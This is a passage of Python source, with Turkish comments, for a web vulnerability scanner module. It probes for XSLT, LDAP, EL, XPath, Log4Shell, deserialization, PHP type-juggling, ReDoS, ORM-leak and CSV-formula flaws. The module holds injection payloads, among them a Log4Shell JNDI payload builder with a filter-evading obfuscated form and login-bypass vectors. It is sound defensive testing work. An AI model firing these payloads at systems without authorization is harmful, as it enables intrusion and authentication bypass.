"""
websecure.scanners.server_injection
-----------------------------------
Sunucu tarafı enjeksiyon sınıfları (Madde 6 — eksik açık sınıfları):

  * XSLT Injection            — XSLT/XPath işlemcisine giden girdi (vendor/aritmetik kanıtı)
  * LDAP Injection            — dizin filtresini bozan girdi (LDAP hata imzası)
  * Expression Language Inj.  — Java EL / SpEL / OGNL değerlendirmesi (Java'ya özgü sonuç)
  * Insecure Deserialization  — istemci girdisindeki serileştirilmiş nesne + bozulmuş
                                nesneye deserializer hatası (format-özgü imza)
  * PHP Type Juggling         — giriş formunda gevşek karşılaştırma (dizi/boolean/0)
                                ile kimlik doğrulama atlama
  * XPath Injection           — XPath motoruna özgü hata sınıfı (tabanda yok)
  * ReDoS                     — süre girdi boyuyla katlanır; küçük boydan güvenli büyüme
  * Log4Shell                 — başlık/parametre/form alanında jetonlu ``${jndi:}``; kanıt
                                yalnız OAST etkileşimi (finalize OAST fazı adlandırır)
  * ORM filtre sızıntısı      — ``password__startswith`` vb. filtre hassas alana göre süzüyor
  * CSV/formül enjeksiyonu    — dışa aktarılan CSV'de nötrleştirilmemiş formül hücresi

Tasarım (SOLID):
  * ``InjectionProbe`` (ABC) — bir sınıfın yüklerini ve KARAR kuralını taşır. Yeni
    sınıf = yeni alt sınıf (Open/Closed); tarayıcı yalnız arayüzü bilir (DIP).
  * ``ServerInjectionScanner(BaseScanner)`` — hedef/parametre/form gezintisi, taban
    karşılaştırması, bütçe ve raporlama (tek sorumluluk: orkestrasyon).
  * ``DeserializationProbe`` ve ``TypeJugglingProber`` girdi biçimi farklı olduğundan
    (serileştirilmiş değer / giriş formu) ayrı akışlardır.

FP ilkeleri (benchmark tuzaklarıyla kilitli):
  * Kanıt yalnız payload YANSIMASI çıkarılmış yanıtta ve TABANDA OLMAYAN imzayla
    sayılır (``strip_reflections``) — yankılayan sayfa açık değildir.
  * Aritmetik kanıtlarda sonuç payload'ın alt-dizesi değildir (71000+923 → 71923).
  * Engel/kısıtlama yanıtları (403/423/429/503) kanıt değildir.
  * Type juggling: iki tutarlı başarısız taban + juggling yanıtında başarı sinyali +
    juggling sonrası yeniden başarısız kontrol (hesap kilidi/oran sınırı durum
    değişimi sahte "atlama" sayılmasın).
"""
from __future__ import annotations

import base64
import binascii
import logging
import re
import secrets
import threading
import time
from abc import ABC, abstractmethod
from concurrent.futures import as_completed
from dataclasses import dataclass, field
from typing import Any, Dict, Iterable, List, Optional, Pattern, Sequence, Tuple
from urllib.parse import parse_qsl, urlparse

import requests as _requests

from .base import BaseScanner, response_seconds
from websecure.core.concurrency import ContextThreadPoolExecutor
from websecure.core.utils.helpers import strip_reflections

logger = logging.getLogger(__name__)

_BLOCKED = frozenset({403, 423, 429, 503})
_EVAL_RESULT = "71923"          # 71000+923 — payload'larda bu dize GEÇMEZ


def _rx(*parts: str) -> Pattern[str]:
    return re.compile("|".join(parts), re.IGNORECASE)


@dataclass(frozen=True)
class ProbePayload:
    value: str
    label: str


@dataclass
class Verdict:
    severity: str
    confidence: str            # high | medium
    evidence: str
    vuln_type: str
    extra: Dict[str, Any] = field(default_factory=dict)


def _clean_text(resp: Any, payload: str) -> str:
    return strip_reflections(str(getattr(resp, "text", "") or "")[:200_000], payload)


def _status(resp: Any) -> int:
    try:
        return int(getattr(resp, "status_code", 0) or 0)
    except (TypeError, ValueError):
        return 0


# ═════════════════════════════════════════════════════════════════════════════
# Yansıyan-değer enjeksiyonları (XSLT / LDAP / EL) — ortak karar şablonu
# ═════════════════════════════════════════════════════════════════════════════
class InjectionProbe(ABC):
    """Bir enjeksiyon sınıfının yükleri + kanıt kuralı.

    ``proof_re`` tabanda olmayıp yanıtta (yansıma dışı) görünürse kesin kanıttır;
    ``hint_re`` (ör. motor hata imzası) yalnız orta güvenli bulgu üretir.
    """

    family: str = ""
    vuln_type: str = ""
    proof_severity: str = "High"
    hint_severity: str = "Medium"
    proof_re: Optional[Pattern[str]] = None
    hint_re: Optional[Pattern[str]] = None

    @abstractmethod
    def payloads(self) -> Sequence[ProbePayload]:
        """Bu sınıfın sırayla denenecek yükleri."""

    def judge(self, base_text: str, resp: Any, payload: ProbePayload) -> Optional[Verdict]:
        if resp is None or _status(resp) in _BLOCKED or _status(resp) == 0:
            return None
        text = _clean_text(resp, payload.value)
        if self.proof_re is not None:
            m = self.proof_re.search(text)
            if m and not self.proof_re.search(base_text or ""):
                return Verdict(self.proof_severity, "high",
                               f"{self.family}: yanıtta değerlendirilmiş kanıt '{m.group(0)[:80]}' "
                               f"(tabanda yok, payload yansıması değil)", self.vuln_type)
        if self.hint_re is not None:
            m = self.hint_re.search(text)
            if m and not self.hint_re.search(base_text or ""):
                return Verdict(self.hint_severity, "medium",
                               f"{self.family}: girdi motor hatası tetikledi '{m.group(0)[:80]}' "
                               f"(tabanda yok)", self.vuln_type)
        return None


class XSLTInjectionProbe(InjectionProbe):
    family = "xslt"
    vuln_type = "XSLT Injection"
    proof_severity = "High"
    # vendor adı ya da XPath aritmetiği (71000+923) — yalnız işlemci üretir.
    proof_re = _rx(r"Apache Software Foundation", r"\blibxslt\b", r"\bSAXON\b", r"Saxonica",
                   r"Transformiix", r"\bXalan\b", rf"\b{_EVAL_RESULT}\b")
    hint_re = _rx(r"XSLTProcessor::", r"xsltApplyStylesheet", r"xsltParseStylesheet",
                  r"javax\.xml\.transform\.\w+", r"TransformerConfigurationException",
                  r"System\.Xml\.Xsl\.\w+", r"XslTransformException", r"net\.sf\.saxon\.\w+",
                  r"\bXTSE\d{4}\b", r"\bXPST\d{4}\b")

    def payloads(self) -> Sequence[ProbePayload]:
        return (
            ProbePayload('<xsl:value-of select="system-property(\'xsl:vendor\')"/>', "vendor"),
            ProbePayload('<xsl:value-of select="71000+923"/>', "xpath_arith"),
            ProbePayload('</xsl:template><xsl:template match="/"><xsl:value-of '
                         'select="system-property(\'xsl:vendor\')"/></xsl:template>', "template_break"),
            ProbePayload("<xsl:value-of select=\"document('ws')\"", "malformed"),
        )


class LDAPInjectionProbe(InjectionProbe):
    family = "ldap"
    vuln_type = "LDAP Injection"
    proof_severity = "High"
    # Dizin istemcisi hata imzaları: filtre girdiyle BOZULDU = filtre birleştirme.
    proof_re = _rx(r"javax\.naming\.(?:directory\.)?(?:InvalidSearchFilterException|"
                   r"InvalidNameException|NamingException)",
                   r"com\.sun\.jndi\.ldap\.\w+", r"\bLDAPException\b", r"Bad search filter",
                   r"ldap_(?:search|list|read|bind)(?:_ext)?\(\)", r"Invalid DN syntax",
                   r"supplied argument is not a valid ldap", r"IPWorksASP\.LDAP",
                   r"Module Products\.LDAPMultiPlugins", r"LdapErr: DSID-[0-9A-F]+",
                   r"System\.DirectoryServices\.(?:Protocols\.)?\w*Exception",
                   r"Novell\.Directory\.Ldap", r"org\.apache\.directory\.api\.ldap",
                   r"unbalanced parenthes[ie]s.{0,30}filter", r"invalid filter")

    def payloads(self) -> Sequence[ProbePayload]:
        return (
            ProbePayload("*)(objectClass=*", "filter_break"),
            ProbePayload(")(|(cn=*", "or_break"),
            ProbePayload("*)(|(&", "unbalanced"),
            ProbePayload("ws\\", "trailing_escape"),
            ProbePayload("*()|&'", "metachar"),
        )


class ELInjectionProbe(InjectionProbe):
    family = "el"
    vuln_type = "Expression Language Injection"
    proof_severity = "Critical"
    hint_severity = "Medium"
    # Java'ya özgü değerlendirme sonuçları: T()/@sınıf@ yalnız SpEL/OGNL'de,
    # getClass().getName() yalnız JVM'de "java.lang.String" döner.
    proof_re = _rx(rf"\b{_EVAL_RESULT}\b", r"java\.lang\.String\b")
    hint_re = _rx(r"javax\.el\.\w+Exception", r"jakarta\.el\.\w+Exception", r"org\.apache\.el\.\w+",
                  r"com\.sun\.el\.\w+", r"org\.springframework\.expression\.\w+",
                  r"Spel(?:Evaluation|Parse)Exception", r"\bEL10\d{2}E\b",
                  r"ognl\.(?:Ognl|NoSuchProperty|MethodFailed)Exception")

    def payloads(self) -> Sequence[ProbePayload]:
        return (
            ProbePayload("${T(java.lang.Math).addExact(71000,923)}", "spel"),
            ProbePayload("#{T(java.lang.Math).addExact(71000,923)}", "spel_template"),
            ProbePayload("*{T(java.lang.Math).addExact(71000,923)}", "thymeleaf_selection"),
            ProbePayload("__${T(java.lang.Math).addExact(71000,923)}__::.x", "thymeleaf_preprocess"),
            ProbePayload("${''.getClass().getName()}", "jsp_el"),
            ProbePayload("#{''.getClass().getName()}", "jsf_el"),
            ProbePayload("%{@java.lang.Math@addExact(71000,923)}", "ognl"),
        )


class XPathInjectionProbe(InjectionProbe):
    """XPath sorgusuna giden girdi: tırnak/köşeli ayraç sorguyu bozar → XPath motoruna
    ÖZGÜ hata sınıfı. (SQLi tarayıcısındaki eski sürüm "gövde %30 büyüdü + durum
    değişti" sezgisiyle Critical "Auth Bypass" veriyordu; o sezgi her dinamik sayfada
    tutuyordu.) SQL hata metinleri burada kanıt sayılmaz — SQLi ayrı fazdır."""
    family = "xpath"
    vuln_type = "XPath Injection"
    proof_severity = "High"
    proof_re = _rx(r"javax\.xml\.xpath\.XPath\w*Exception", r"XPathExpressionException",
                   r"System\.Xml\.XPath\.XPathException", r"MS\.Internal\.Xml\.XPath",
                   r"org\.apache\.xpath\.\w+", r"net\.sf\.saxon\.trans\.XPathException",
                   r"lxml\.etree\.XPath(?:Eval|Syntax)Error", r"\bXPath(?:Eval|Syntax)Error\b",
                   r"SimpleXMLElement::xpath\(\)", r"DOMXPath::(?:query|evaluate)\(\)",
                   r"xmlXPathEval: evaluation failed", r"xmlXPathCompOpEval",
                   r"Expression must evaluate to a node-set", r"Invalid XPath expression",
                   r"XPST0003", r"XPDY0002")

    def payloads(self) -> Sequence[ProbePayload]:
        return (
            ProbePayload("'", "single_quote"),
            ProbePayload('"', "double_quote"),
            ProbePayload("')]/wsv", "predicate_break"),
            ProbePayload("wsv' and count(/*)=1 and 'a'='a", "xpath_func"),
        )


REFLECTED_PROBES: Tuple[InjectionProbe, ...] = (
    XSLTInjectionProbe(), LDAPInjectionProbe(), ELInjectionProbe(), XPathInjectionProbe(),
)


# ═════════════════════════════════════════════════════════════════════════════
# Log4Shell (CVE-2021-44228) — OAST jetonlu JNDI araması
# ═════════════════════════════════════════════════════════════════════════════
# Authorization/Cookie BİLEREK yok: kimlikli taramanın oturum başlığını ezerdi.
LOG4J_HEADERS: Tuple[str, ...] = ("User-Agent", "Referer", "X-Forwarded-For", "X-Api-Version")


def log4j_payload(token: str, domain: str, obfuscate: bool = False) -> str:
    """``${jndi:ldap://<jeton>.<oast>/a}``; ``obfuscate`` → ``${lower:}`` ile basit
    imza tabanlı filtreleri aşan biçim (Log4j yine çözer)."""
    host = f"{token}.{domain.strip('.')}"
    if obfuscate:
        return "${${lower:j}ndi:${lower:l}dap://" + host + "/a}"
    return "${jndi:ldap://" + host + "/a}"


# ═════════════════════════════════════════════════════════════════════════════
# ReDoS — GÜVENLİ büyüme testi
# ═════════════════════════════════════════════════════════════════════════════
class ReDoSProber:
    """Felaket geri-izleme (catastrophic backtracking): süre girdi uzunluğuyla
    KATLANARAK büyür. Eski test ``"a"*50 + "!"`` gönderiyordu — açık bir regex için
    2^50 adım: sunucu iş parçacığı (Node'da TÜM site) fiilen sonsuza dek kilitlenir.

    Burada boy küçükten büyür (14 → 28, 2'şer) ve sunucu süresi tabanı ``SLOW`` saniye
    aştığı İLK boyda durulur; en kötü durumda sunucu birkaç saniye meşgul olur.
    Kanıt: (1) yavaşlık tekrarlanır, (2) 2 karakter kısası belirgin biçimde hızlıdır
    (katlanma), (3) aynı uzunlukta geri-izleme tetiklemeyen girdi hızlıdır."""

    FAMILIES: Tuple[Tuple[str, str], ...] = (("a", "!"), ("1", "x"), ("a@", "!"))
    # 2'şer karakter: dik (karakter başına ×2) bir desende bile bir adım en çok ×4 —
    # eşik aşılınca durulduğundan sunucu en kötü birkaç saniye meşgul kalır.
    SIZES: Tuple[int, ...] = (14, 16, 18, 20, 22, 24, 26, 28)
    SLOW = 1.5          # taban üstü saniye — ilk aşan boyda DURULUR (daha büyüğü gönderilmez)
    GROWTH = 2.0        # 2 karakter uzama ile taban-üstü sürenin en az bu kat artması

    def probe(self, timed, make_url) -> Optional[Tuple[Verdict, str]]:
        """``timed(url) -> sunucu süresi|None``; ``make_url(değer) -> url``."""
        base_vals = [timed(make_url("wsv" + "b" * 20)) for _ in range(2)]
        if any(v is None for v in base_vals):
            return None
        base = max(v for v in base_vals if v is not None)
        for unit, tail in self.FAMILIES:
            prev: Optional[float] = None
            for n in self.SIZES:
                payload = unit * (n // len(unit)) + tail
                t = timed(make_url(payload))
                if t is None:
                    break
                if t > base + self.SLOW:
                    again = timed(make_url(payload))
                    ctrl = timed(make_url("b" * len(payload)))
                    grew = prev is not None and (t - base) >= self.GROWTH * max(prev - base, 0.05)
                    if (again is not None and again > base + self.SLOW and grew
                            and ctrl is not None and ctrl < base + self.SLOW / 3):
                        return Verdict(
                            "Medium", "high",
                            f"Sunucu süresi uzunlukla katlandı: {n - 2} karakter {prev:.2f}s, "
                            f"{n} karakter {t:.2f}s/{again:.2f}s (taban {base:.2f}s); aynı "
                            f"uzunlukta normal girdi {ctrl:.2f}s — felaket geri-izleme",
                            "ReDoS (Regular Expression Denial of Service)",
                            {"input_length": len(payload)}), payload
                    break
                prev = t
        return None


# ═════════════════════════════════════════════════════════════════════════════
# ORM filtre sızıntısı (Django / Ransack / Prisma / Strapi / where)
# ═════════════════════════════════════════════════════════════════════════════
_ORM_SENSITIVE = re.compile(r"pass(?:word|wd)?|hash|secret|token|otp|reset|api_?key|salt|pin\b",
                            re.I)
_LIST_KEYS = ("results", "data", "items", "rows", "records", "users", "list", "content",
              "docs", "hits", "entries")


def json_item_count(resp: Any) -> Optional[int]:
    """JSON yanıttaki kayıt sayısı (dizi ya da yaygın sarmalayıcıdaki dizi)."""
    if resp is None or not 200 <= _status(resp) < 300:
        return None
    try:
        import json as _json
        data = _json.loads(str(getattr(resp, "text", "") or ""))
    except ValueError:
        return None
    if isinstance(data, list):
        return len(data)
    if isinstance(data, dict):
        for k in _LIST_KEYS:
            if isinstance(data.get(k), list):
                return len(data[k])
            inner = data.get(k)
            if isinstance(inner, dict):
                for k2 in _LIST_KEYS:
                    if isinstance(inner.get(k2), list):
                        return len(inner[k2])
    return None


def json_item_keys(resp: Any) -> List[str]:
    try:
        import json as _json
        data = _json.loads(str(getattr(resp, "text", "") or ""))
    except ValueError:
        return []
    items: Any = data
    if isinstance(data, dict):
        items = next((data[k] for k in _LIST_KEYS if isinstance(data.get(k), list)), [])
    if isinstance(items, list) and items and isinstance(items[0], dict):
        return [str(k) for k in items[0].keys()]
    return []


class ORMLeakProber:
    """Filtre sözdizimi istemciye açıksa ``password__startswith=a`` gibi filtrelerle
    gizli alan karakter karakter çıkarılabilir (yanıt yalnız sonuç SAYISINI gösterse
    bile). Kanıt üçlüsü: boş önek tüm kayıtları, imkânsız önek HİÇBİRİNİ döndürür;
    var olmayan alan adıyla aynı filtre yok sayılır (ya da 4xx) — yani sunucu GERÇEKTEN
    o hassas alana göre süzüyor. Yalnız GET; veri değişmez."""

    SYNTAXES: Tuple[Tuple[str, str], ...] = (
        ("django", "{f}__startswith"),
        ("ransack", "q[{f}_start]"),
        ("prisma", "filter[{f}][startsWith]"),
        ("strapi", "filters[{f}][$startsWith]"),
        ("where", "where[{f}][startsWith]"),
    )

    @staticmethod
    def fields(keys: Sequence[str]) -> List[str]:
        named = [k for k in keys if _ORM_SENSITIVE.search(k)]
        return list(dict.fromkeys(["password"] + named))[:3]

    def probe(self, get, url: str, base_count: int,
              keys: Sequence[str]) -> Optional[Tuple[Verdict, str]]:
        """``get(url) -> yanıt``. ``base_count`` > 0 olmalı."""
        from urllib.parse import urlencode
        sep = "&" if "?" in url else "?"
        impossible = "wsv" + secrets.token_hex(5)

        def with_param(tmpl: str, field: str, value: str) -> str:
            return url + sep + urlencode({tmpl.format(f=field): value})

        for label, tmpl in self.SYNTAXES:
            for field_name in self.fields(keys):
                none = json_item_count(get(with_param(tmpl, field_name, impossible)))
                if none != 0:
                    continue                       # filtre yok sayıldı / desteklenmiyor
                every = json_item_count(get(with_param(tmpl, field_name, "")))
                if every != base_count:
                    continue
                ctrl_resp = get(with_param(tmpl, "wsvnofield" + secrets.token_hex(3), impossible))
                ctrl = json_item_count(ctrl_resp)
                if not (ctrl == base_count or 400 <= _status(ctrl_resp) < 500):
                    continue                       # bilinmeyen alan da "hiç" → ayırt edilemez
                payload = tmpl.format(f=field_name)
                return Verdict(
                    "High", "high",
                    f"'{payload}' filtresi istemciye açık ({label} sözdizimi): boş önek "
                    f"{every} kayıt, imkânsız önek 0 kayıt, var olmayan alan filtresi yok "
                    f"sayıldı — '{field_name}' değeri önek denemeleriyle karakter karakter "
                    "çıkarılabilir",
                    "ORM Filter Leak (Sensitive Field Oracle)",
                    {"syntax": label, "field": field_name}), payload
        return None


# ═════════════════════════════════════════════════════════════════════════════
# CSV / formül enjeksiyonu — dışa aktarımda nötrleştirme yok mu?
# ═════════════════════════════════════════════════════════════════════════════
_EXPORT_URL = re.compile(r"export|download|\.csv\b|format=csv|\.xlsx?\b|report", re.I)
_NUMERIC_CELL = re.compile(r"[+-]?[\d.,\s()]+%?")
# =SUM(…), @SUM(…), +cmd|…, -2+3 … — yalnız "-" / "+" ile başlayan madde işareti/metin
# ("- not", "-- ayraç") formül sayılmaz: ardından harf, "(" ya da "=@" gelmeli.
_FORMULA_CELL = re.compile(r"(?:=.|@[A-Za-z(]|[+-][A-Za-z(=@])")


def formula_cells(text: str, limit: int = 3) -> List[str]:
    """CSV içinde formül olarak çalışacak hücreler (=, +, -, @, sekme, CR ile başlayan,
    sayı/telefon olmayan). ``'=`` biçiminde kaçırılmış hücreler sayılmaz."""
    import csv
    import io
    out: List[str] = []
    try:
        rows = csv.reader(io.StringIO(text[:200_000]))
        for i, row in enumerate(rows):
            if i > 500:
                break
            for cell in row:
                c = (cell or "").strip(" ")
                if _FORMULA_CELL.match(c) and not _NUMERIC_CELL.fullmatch(c):
                    out.append(c[:80])
                    if len(out) >= limit:
                        return out
    except csv.Error:
        return out
    return out


# ═════════════════════════════════════════════════════════════════════════════
# Insecure Deserialization — serileştirilmiş girdi tespiti + bozulmuş nesne yoklaması
# ═════════════════════════════════════════════════════════════════════════════
@dataclass(frozen=True)
class SerialFormat:
    name: str
    detect: Pattern[str]                 # girdinin DEĞERİNDE bu biçim var mı
    corrupt_seed: str                    # biçimin başlığı + bozuk gövde (yıkıcı değil)
    error_re: Pattern[str]               # deserializer'ın kendi hata imzası


_SERIAL_FORMATS: Tuple[SerialFormat, ...] = (
    SerialFormat("Java", _rx(r"^rO0AB", r"^aced0005"),
                 "rO0ABXNyABF3cy5wcm9iZS5Ccm9rZW4AAAAAAAAAAQIAAHhw/w==",
                 _rx(r"java\.io\.(?:StreamCorruptedException|InvalidClassException|"
                     r"OptionalDataException|InvalidObjectException)",
                     r"java\.lang\.ClassNotFoundException", r"ObjectInputStream\.readObject",
                     r"invalid stream header", r"ws\.probe\.Broken")),
    SerialFormat("PHP", _rx(r'^[Oa]:\d+:[{"]', r"^(?:Tz|YT)o[0-9A-Za-z+/]"),
                 'O:9:"WsProbeXx":1:{s:1:"a";',
                 _rx(r"unserialize\(\):\s*Error at offset", r"__PHP_Incomplete_Class",
                     r"WsProbeXx")),
    SerialFormat("Python pickle", _rx(r"^gASV", r"^gAN[a-zA-Z0-9]", r"^gAJ[a-zA-Z0-9]"),
                 "gASVCwAAAAAAAACMB3dzcHJvYmWU",
                 _rx(r"(?:_pickle\.|pickle\.)?UnpicklingError", r"pickle data was truncated")),
    SerialFormat("Ruby Marshal", _rx(r"^BAh[0-9A-Za-z+/]"),
                 "BAhvOg1Xc1Byb2JlWHg=",
                 _rx(r"marshal data too short", r"incompatible marshal file format",
                     r"undefined class/module WsProbeXx")),
    SerialFormat(".NET BinaryFormatter", _rx(r"^AAEAAAD/////"),
                 "AAEAAAD/////AQAAAAAAAAAMAgAAAAd3c3Byb2Jl",
                 _rx(r"System\.Runtime\.Serialization\.SerializationException",
                     r"not a valid binary format", r"End of Stream encountered before parsing")),
)

# __VIEWSTATE/LosFormatter imzalı (MAC) gelir: tek başına bulgu değildir.
_SKIP_SERIAL_NAMES = re.compile(r"^__(?:VIEWSTATE|EVENTVALIDATION|VIEWSTATEGENERATOR)", re.I)


def classify_serialized(value: str) -> Optional[SerialFormat]:
    """Değer bilinen bir serileştirme biçiminde mi? (URL/çerez değeri olduğu gibi)."""
    v = (value or "").strip()
    if len(v) < 8:
        return None
    for fmt in _SERIAL_FORMATS:
        if fmt.detect.search(v):
            return fmt
    return None


class DeserializationProbe:
    """Girdi biçimini tespit eder ve aynı biçimde bozulmuş nesne üretir."""

    formats: Tuple[SerialFormat, ...] = _SERIAL_FORMATS

    @staticmethod
    def corrupt(fmt: SerialFormat, original: str) -> str:
        """Orijinal nesne base64 ise baytını bozarak; değilse biçimin tohum nesnesi."""
        if original:
            try:
                raw = base64.b64decode(original + "=" * (-len(original) % 4), validate=True)
                if len(raw) > 8:
                    mid = len(raw) // 2
                    broken = raw[:mid] + bytes([raw[mid] ^ 0xFF]) + b"\xff\xfe"
                    return base64.b64encode(broken).decode()
            except (binascii.Error, ValueError):
                pass
        return fmt.corrupt_seed

    @staticmethod
    def judge(fmt: SerialFormat, base_text: str, resp: Any, payload: str) -> Optional[Verdict]:
        if resp is None or _status(resp) in _BLOCKED or _status(resp) == 0:
            return None
        text = _clean_text(resp, payload)
        m = fmt.error_re.search(text)
        if m and not fmt.error_re.search(base_text or ""):
            return Verdict("High", "high",
                           f"{fmt.name} deserializer hatası '{m.group(0)[:80]}' — sunucu istemci "
                           f"girdisini serileştirilmiş nesne olarak çözüyor (tabanda yok)",
                           f"Insecure Deserialization — {fmt.name}", {"format": fmt.name})
        return None


# ═════════════════════════════════════════════════════════════════════════════
# PHP Type Juggling — giriş formunda gevşek karşılaştırma ile atlama
# ═════════════════════════════════════════════════════════════════════════════
_PASSWORD_NAME = re.compile(r"pass|pwd|secret|token|otp|code|pin", re.I)
_FAIL_WORDS = re.compile(r"invalid|incorrect|wrong|failed|denied|unauthori[sz]ed|"
                         r"hatal[ıi]|başarısız|yanlış|geçersiz", re.I)
_STRCMP_WARN = _rx(r"strcmp\(\) expects parameter \d+ to be string, array given",
                   r"strcmp\(\): Argument #\d+ \(\$string\d\) must be of type string, array given",
                   r"(?:md5|sha1|hash)\(\) expects parameter \d+ to be string, array given")
_SESSION_COOKIE = re.compile(r"sess|sid|auth|token|login|jwt", re.I)
_CSRF_COOKIE = re.compile(r"csrf|xsrf", re.I)


@dataclass
class _LoginShape:
    status: int
    length: int
    location: str
    fail_word: bool
    cookies: frozenset


class TypeJugglingProber:
    """Gevşek karşılaştırma vektörleri (dizi → strcmp NULL, true, 0, sihirli 0e hash)."""

    VARIANTS: Tuple[Tuple[str, str], ...] = (
        ("array", "form-array"),     # password[]=  → strcmp(array) == 0
        ("true", "json-true"),       # {"password": true}  == "x" → true
        ("zero", "json-zero"),       # {"password": 0}  (PHP<8: 0 == "abc")
        ("magic", "magic-0e"),       # 240610708 → md5 0e… == stored 0e… hash
    )

    @staticmethod
    def shape(resp: Any) -> _LoginShape:
        hdrs = getattr(resp, "headers", {}) or {}
        set_cookie = str(hdrs.get("Set-Cookie", "") or "")
        names = frozenset(n.strip().split("=", 1)[0].lower()
                          for n in re.split(r",(?=[^;,]+=)", set_cookie) if "=" in n)
        text = str(getattr(resp, "text", "") or "")
        return _LoginShape(_status(resp), len(text), str(hdrs.get("Location", "") or ""),
                           bool(_FAIL_WORDS.search(text[:50_000])), names)

    @staticmethod
    def consistent(a: _LoginShape, b: _LoginShape) -> bool:
        if a.status != b.status or a.location != b.location or a.fail_word != b.fail_word:
            return False
        hi = max(a.length, b.length, 1)
        return abs(a.length - b.length) / hi <= 0.05

    @staticmethod
    def bypass_signals(base: _LoginShape, hit: _LoginShape) -> List[str]:
        sig: List[str] = []
        if hit.status in _BLOCKED or hit.status >= 500 or hit.status == 0:
            return sig
        if base.status in (401, 403) and 200 <= hit.status < 400:
            sig.append(f"durum {base.status}→{hit.status}")
        if hit.status in (301, 302, 303, 307, 308) and hit.location and hit.location != base.location \
                and not re.search(r"log[-_]?in|sign[-_]?in|error|fail", hit.location, re.I):
            sig.append(f"yönlendirme → {hit.location[:80]}")
        new_sess = {c for c in hit.cookies - base.cookies
                    if _SESSION_COOKIE.search(c) and not _CSRF_COOKIE.search(c)}
        if new_sess:
            sig.append(f"yeni oturum çerezi: {', '.join(sorted(new_sess))[:80]}")
        if base.fail_word and not hit.fail_word and 200 <= hit.status < 400:
            sig.append("başarısız-giriş metni kayboldu")
        return sig


# ═════════════════════════════════════════════════════════════════════════════
# Tarayıcı
# ═════════════════════════════════════════════════════════════════════════════
_TEXTUAL_INPUT = frozenset({"", "text", "search", "email", "url", "tel", "hidden",
                            "textarea", "number"})


class ServerInjectionScanner(BaseScanner):
    """XSLT / LDAP / EL / Deserialization / PHP Type Juggling tarayıcısı."""

    name = "server_injection"

    MAX_TARGETS = 30
    MAX_PARAMS_PER_TARGET = 6
    MAX_FORMS = 12
    MAX_LOGIN_FORMS = 5
    MAX_REDOS_UNITS = 6
    MAX_LOG4J_URLS = 10
    MAX_ORM_URLS = 12
    MAX_CSV_URLS = 6

    _API_PATH = re.compile(r"/api/|/v\d+/|/rest/|\.json\b", re.I)

    def __init__(self, session=None, results: Optional[Dict] = None, debug: bool = False,
                 probes: Optional[Sequence[InjectionProbe]] = None,
                 timeout: float = 10.0, deadline: Optional[float] = None,
                 oast_domain: Optional[str] = None):
        super().__init__(session=session, results=results, debug=debug)
        self.probes: Tuple[InjectionProbe, ...] = tuple(probes or REFLECTED_PROBES)
        self.deser = DeserializationProbe()
        self.juggler = TypeJugglingProber()
        self.redos = ReDoSProber()
        self.orm = ORMLeakProber()
        self.oast_domain = (oast_domain or "").strip(".") or None
        self.oob_tokens_sent = 0
        self.timeout = float(timeout)
        self.deadline = deadline
        self.requests_sent = 0
        self._count_lock = threading.Lock()
        self.findings: List[Dict[str, Any]] = []

    # ---- yardımcılar ---------------------------------------------------------
    def _time_left(self) -> bool:
        return self.deadline is None or time.monotonic() < self.deadline

    def _count(self) -> None:
        with self._count_lock:
            self.requests_sent += 1

    def _get(self, url: str, **kw) -> Optional[Any]:
        if not self._time_left():
            return None
        self._count()
        try:
            return self.session.get(url, timeout=self.timeout, allow_redirects=False, **kw)
        except _requests.exceptions.RequestException as exc:
            self.logger.debug(f"[{self.name}] GET {url[:120]} başarısız: {exc!r}")
            return None

    def _request(self, method: str, url: str, **kw) -> Optional[Any]:
        if not self._time_left():
            return None
        self._count()
        try:
            return self.session.request(method, url, timeout=self.timeout,
                                        allow_redirects=False, **kw)
        except _requests.exceptions.RequestException as exc:
            self.logger.debug(f"[{self.name}] {method} {url[:120]} başarısız: {exc!r}")
            return None

    def _login_request(self, action: str, **kw) -> Optional[Any]:
        """Giriş denemesi — yanıtın yazdığı çerezler paylaşılan oturumdan GERİ ALINIR.

        Başarılı bir atlama (ya da başarısız girişte oturum yenileme) sunucunun
        çerezini ortak jar'a yazar: kimlikli taramada kullanıcının oturumunu ezip
        sonraki tüm fazları başka kimlikle (ya da oturumsuz) koşturur. Ayrı oturum
        Tor/throttle/devre kesici adaptörlerini kaybettireceğinden yalnız bu
        yanıtın dokunduğu çerez adları istek öncesi hâline döndürülür.
        """
        jar = getattr(self.session, "cookies", None)
        try:
            before = {(c.domain, c.path, c.name): c for c in jar} if jar is not None else {}
        except Exception as _swallowed:
            logger.debug("%s yutuldu: %r", "scanners.server_injection._login_request", _swallowed)
            before = {}
        resp = self._request("POST", action, **kw)
        if resp is None or jar is None:
            return resp
        try:
            touched = {c.name for c in getattr(resp, "cookies", None) or []}
            for c in [c for c in jar if c.name in touched]:
                jar.clear(c.domain, c.path, c.name)
            for key, c in before.items():
                if key[2] in touched:
                    jar.set_cookie(c)
        except Exception as exc:  # noqa: BLE001 — geri alma hatası taramayı düşürmesin
            self.logger.debug(f"[{self.name}] çerez geri alma: {exc!r}")
        return resp

    def _emit(self, verdict: Verdict, url: str, param: str, payload: str,
              location: str, resp: Any = None) -> None:
        extra = {"confidence": verdict.confidence, "injection_point": location,
                 "scanner": self.name, **verdict.extra}
        if resp is not None:
            extra["response_snippet"] = str(getattr(resp, "text", "") or "")[:600]
            extra["status_code"] = _status(resp)
        before = len(self._seen_findings)
        self.report_finding(vuln_type=verdict.vuln_type, url=url, param=param, payload=payload,
                            severity=verdict.severity, evidence=verdict.evidence, extra=extra)
        if len(self._seen_findings) > before:
            self.findings.append({"type": verdict.vuln_type, "url": url, "parameter": param,
                                  "severity": verdict.severity, "payload": payload})

    # ---- 1) query parametreleri ---------------------------------------------
    def _query_unit(self, url: str, param: str) -> None:
        # Taban, probe'larla AYNI yönlendirme davranışında (allow_redirects=False).
        base = self._get(url)
        if base is None or not self.path_exists(base) or _status(base) in _BLOCKED:
            return
        base_text = str(getattr(base, "text", "") or "")[:200_000]
        for probe in self.probes:
            for pl in probe.payloads():
                if not self._time_left():
                    return
                target = self.inject_param(url, param, pl.value)
                resp = self._get(target)
                verdict = probe.judge(base_text, resp, pl)
                if verdict:
                    self._emit(verdict, url, param, pl.value, f"query:{param}", resp)
                    break          # sınıf kanıtlandı → sonraki sınıf
        original = dict(parse_qsl(urlparse(url).query)).get(param, "")
        self._deser_value(url, param, original, base_text,
                          lambda v: self._get(self.inject_param(url, param, v)), f"query:{param}")

    # ---- 2) form alanları -----------------------------------------------------
    def _form_unit(self, form: Dict[str, Any]) -> None:
        action = str(form.get("action") or form.get("url") or "")
        if not action.startswith(("http://", "https://")):
            return
